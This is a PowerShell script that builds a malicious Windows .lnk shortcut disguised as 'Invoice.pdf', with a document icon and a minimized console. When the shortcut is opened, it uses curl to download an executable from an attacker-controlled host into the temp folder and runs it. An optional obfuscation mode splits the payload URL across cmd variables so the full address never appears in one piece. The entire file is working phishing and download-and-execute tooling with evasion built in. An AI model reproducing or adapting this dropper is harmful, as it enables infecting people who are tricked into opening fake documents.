# make_lnk.ps1 - single-file .lnk dropper.
#
# .lnk is the one extension Explorer never shows, even with "file name
# extensions" on: "Invoice.pdf.lnk" displays as "Invoice.pdf".
#
# Two flavors:
#   (default)      cmd /c curl -fsS --retry 3 ... && if exist ... start
#   -Obfuscate     url split across cmd variables + delayed expansion
#
#   powershell -File tools\make_lnk.ps1 -Name "Invoice.pdf" \
#       -PayloadUrl "http://203.0.113.7:10013/s" -Key "prase-key"
param(
    [string]$Name = "Invoice.pdf",
    [string]$PayloadUrl = "http://127.0.0.1:10013/s",
    [string]$Key = "prase-key",
    [string]$OutDir = (Join-Path $env:USERPROFILE "Desktop"),
    [string]$PayloadName = "~rbh_stage1.exe",
    [string]$Icon = "%SystemRoot%\System32\imageres.dll,4",
    [string]$WorkDir = "$env:SystemRoot\System32",
    [int]$Retries = 3,
    [int]$ConnectTimeout = 10,
    [switch]$Obfuscate
)

$ErrorActionPreference = 'Stop'
$target = Join-Path $env:TEMP $PayloadName
$hdr = 'X-RBH-Key:' + $Key
# -f (fail) matters: without it a 404 body lands in the target and gets
# executed as a broken exe. --retry rides out a flaky link.
$curl = 'curl -fsS --retry ' + $Retries + ' --retry-delay 1 --connect-timeout ' + $ConnectTimeout

if ($Obfuscate) {
    # Split the URL and rebuild it at run time: the properties line never
    # shows a connectable address in one piece.
    $cut = [Math]::Max(8, [Math]::Min($PayloadUrl.Length - 4, [Math]::Floor($PayloadUrl.Length / 2) + (Get-Random -Maximum 7) - 3))
    $part1 = $PayloadUrl.Substring(0, $cut)
    $part2 = $PayloadUrl.Substring($cut)
    $arguments = '/v:on /c "set a=' + $part1 + '& set b=' + $part2 +
                 '& set o=%TEMP%\' + $PayloadName + '& ' + $curl + ' -H "' + $hdr +
                 '" -o "!o!" !a!!b! && if exist "!o!" start "" /b "!o!""'
} else {
    $arguments = '/c ' + $curl + ' -H "' + $hdr + '" -o "' + $target + '" ' + $PayloadUrl +
                 ' && if exist "' + $target + '" start "" /b "' + $target + '"'
}

$lnkPath = Join-Path $OutDir ($Name + '.lnk')
$shell = New-Object -ComObject WScript.Shell
$shortcut = $shell.CreateShortcut($lnkPath)
$shortcut.TargetPath = "$env:SystemRoot\System32\cmd.exe"
$shortcut.Arguments = $arguments
$shortcut.WorkingDirectory = $WorkDir
$shortcut.WindowStyle = 7   # minimized: the console flashes rather than sits
$shortcut.IconLocation = $Icon
$shortcut.Description = $Name
$shortcut.Save()

Write-Output ("[+] " + $lnkPath)
Write-Output ("    displays as: " + $Name)
Write-Output ("    runs: " + $arguments)
